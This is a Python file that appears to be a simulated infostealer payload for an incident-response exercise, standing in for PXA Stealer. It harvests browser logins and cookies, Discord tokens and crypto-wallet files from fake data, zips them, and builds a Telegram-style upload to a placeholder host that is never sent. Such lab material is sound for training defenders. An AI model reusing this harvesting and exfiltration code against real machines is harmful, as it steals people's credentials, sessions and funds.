# Case E payload (harmless stand-in for PXA Stealer / Braodo: a stealer shipped with its own CPython
# runtime, the interpreter renamed to a Windows process name, the payload as a .pyc only).
# ir_setup_win.py fills the @@...@@ fields and compiles this file with the bundled interpreter
# (or packs it with PyInstaller); the source never reaches the victim machine.
# Fake data only: it reads fake browser-profile files that the scenario wrote, zips them in memory
# and builds a Telegram-style upload request that is never opened. No subprocess, no socket.
import io
import json
import os
import re
import shutil
import sqlite3
import tempfile
import time
import urllib.request
import zipfile

CAMPAIGN = "@@TAG@@"
BOT = "@@BOT@@"
CHAT = "@@CHAT@@"
API = f"https://api.telegram.pyfir.invalid/bot{BOT}/sendDocument"
BROWSERS = {"Chrome": r"Google\Chrome\User Data", "Edge": r"Microsoft\Edge\User Data",
            "Brave": r"BraveSoftware\Brave-Browser\User Data"}
LOOT = {"passwords": [], "cookies": [], "tokens": [], "wallets": {}}
STATE = {"sent": 0, "last": None}


def query(db, sql):
    tmp = os.path.join(tempfile.gettempdir(), f"tmp{os.getpid()}.db")  # browsers lock the live file
    shutil.copyfile(db, tmp)
    try:
        con = sqlite3.connect(tmp)
        rows = con.execute(sql).fetchall()
        con.close()
        return rows
    finally:
        os.unlink(tmp)


def browsers(local):
    for name, rel in BROWSERS.items():
        prof = os.path.join(local, rel, "Default")
        if os.path.isfile(os.path.join(prof, "Login Data")):
            for url, user, pw in query(os.path.join(prof, "Login Data"),
                                       "SELECT origin_url, username_value, password_value FROM logins"):
                LOOT["passwords"].append(f"{name} | {url} | {user} | {pw}")
        if os.path.isfile(os.path.join(prof, "Network", "Cookies")):
            for host, cname, value in query(os.path.join(prof, "Network", "Cookies"),
                                            "SELECT host_key, name, value FROM cookies"):
                LOOT["cookies"].append(f"{host}\tTRUE\t/\tFALSE\t0\t{cname}\t{value}")


def discord(roaming):
    d = os.path.join(roaming, "discord", "Local Storage", "leveldb")
    for f in os.listdir(d) if os.path.isdir(d) else ():
        with open(os.path.join(d, f), errors="ignore") as fh:
            LOOT["tokens"] += re.findall(r"mfa\.[\w-]{20,}|[\w-]{24}\.[\w-]{6}\.[\w-]{27,}", fh.read())


def wallets(roaming):
    for name in ("Exodus", "Electrum"):
        d = os.path.join(roaming, name)
        for root, _, files in os.walk(d):
            for f in files:
                with open(os.path.join(root, f), "rb") as fh:
                    LOOT["wallets"][f"{name}/{f}"] = fh.read()


def pack():
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("Passwords.txt", "\n".join(LOOT["passwords"]))
        z.writestr("Cookies.txt", "\n".join(LOOT["cookies"]))
        z.writestr("Discord.txt", "\n".join(LOOT["tokens"]))
        for k, v in LOOT["wallets"].items():
            z.writestr("Wallets/" + k, v)
    return buf.getvalue()


def send(blob):
    caption = (f"[{CAMPAIGN}] {os.environ.get('COMPUTERNAME', '?')}\\{os.environ.get('USERNAME', '?')} "
               f"pw={len(LOOT['passwords'])} ck={len(LOOT['cookies'])} tk={len(LOOT['tokens'])}")
    b = "----pyfir" + CAMPAIGN
    body = (f"--{b}\r\nContent-Disposition: form-data; name=\"chat_id\"\r\n\r\n{CHAT}\r\n"
            f"--{b}\r\nContent-Disposition: form-data; name=\"caption\"\r\n\r\n{caption}\r\n"
            f"--{b}\r\nContent-Disposition: form-data; name=\"document\"; filename=\"{CAMPAIGN}.zip\"\r\n\r\n"
            ).encode() + blob + f"\r\n--{b}--\r\n".encode()
    STATE["last"] = caption
    return urllib.request.Request(API, data=body, headers={"Content-Type": "multipart/form-data; boundary=" + b})


def main():
    browsers(os.environ["LOCALAPPDATA"])
    discord(os.environ["APPDATA"])
    wallets(os.environ["APPDATA"])
    req = send(pack())  # never opened
    STATE["sent"] += 1
    del req
    while True:  # stay resident so the memory can be captured
        time.sleep(30)


main()
